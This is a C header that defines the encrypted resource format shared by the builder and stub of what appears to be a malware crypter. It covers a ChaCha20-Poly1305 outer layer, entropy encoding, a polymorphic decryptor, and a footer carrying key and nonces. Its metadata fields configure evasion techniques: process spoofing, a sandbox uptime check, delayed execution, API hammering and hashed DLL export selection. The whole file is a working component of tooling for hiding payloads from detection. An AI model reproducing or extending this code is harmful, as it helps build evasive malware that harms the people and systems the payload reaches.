#pragma once

#include <Windows.h>
#include <stddef.h>

/*
 * ==========================================================================
 *  PayloadFormat.h - v2 resource contract shared by Builder and Stub
 * ==========================================================================
 *
 *  Resource layout:
 *
 *    [ entropy_encoded( control_record || payload_record ) ]
 *    [ PAYLOAD_FOOTER ]
 *
 *  control_record = ChaCha20-Poly1305(PAYLOAD_METADATA_V2)
 *  payload_record = ChaCha20-Poly1305([mutated decryptor][inner ciphertext])
 *
 *  The footer is not entropy-encoded: the Stub needs key material and nonce
 *  before it can decode the records.  It is authenticated as AAD by both tags.
 *
 *  The inner Compound cipher and the polymorphic 34-byte decryptor remain the
 *  inner layer.  v2 replaces only the former outer XTEA layer.
 * ==========================================================================
 */

#define POLY_PAYLOAD_FORMAT_VERSION 2u
#define POLY_AEAD_ALG_CHACHA20_POLY1305 1u

#define POLY_AEAD_KEY_LEN   32u
#define POLY_AEAD_NONCE_LEN 12u
#define POLY_AEAD_TAG_LEN   16u

/* UpdateResource can leave alignment padding after the footer. */
#define POLY_FOOTER_SEARCH_LEN 128u

#pragma pack(push, 1)

typedef struct _PAYLOAD_FOOTER {
    DWORD magic;                 /* XOR of the eight key-material DWORDs */
    WORD  format_version;        /* POLY_PAYLOAD_FORMAT_VERSION           */
    WORD  footer_size;           /* sizeof(PAYLOAD_FOOTER)                */
    BYTE  algorithm;             /* POLY_AEAD_ALG_CHACHA20_POLY1305       */
    BYTE  reserved[3];
    DWORD control_plain_len;     /* sizeof(PAYLOAD_METADATA_V2)           */
    DWORD payload_plain_len;     /* mutated decryptor + inner ciphertext  */
    BYTE  key[POLY_AEAD_KEY_LEN];
    BYTE  nonce_control[POLY_AEAD_NONCE_LEN];
    BYTE  nonce_payload[POLY_AEAD_NONCE_LEN];
} PAYLOAD_FOOTER;

/*
 * Sensitive metadata lives inside control_record and is therefore encrypted.
 * key material, nonces and lengths belong to the public footer.
 */
typedef struct _PAYLOAD_METADATA_V2 {
    DWORD orig_size;             /* original decompressed payload size */
    DWORD stub_size;             /* mutated ASM decryptor size         */
    DWORD export_hash;           /* Djb2(export, key[0..3]); 0 = none  */
    BYTE  dll_idx[3];             /* indices into the XOR-encoded pool  */
    BYTE  pad;
    CHAR  export_arg[128];
    CHAR  spoof_exe[64];
    CHAR  semaphore_name[32];
    DWORD sleep_fwd_ms;
    DWORD uptime_min;
    DWORD hammer_ms;
    DWORD flags;
} PAYLOAD_METADATA_V2;

#pragma pack(pop)

static_assert(sizeof(PAYLOAD_FOOTER) == 76,
    "PAYLOAD_FOOTER size changed - update builder, stub and tests together");
static_assert(sizeof(PAYLOAD_METADATA_V2) == 256,
    "PAYLOAD_METADATA_V2 size changed - update builder, stub and tests together");
static_assert(offsetof(PAYLOAD_FOOTER, key) == 20,
    "PAYLOAD_FOOTER key offset changed");
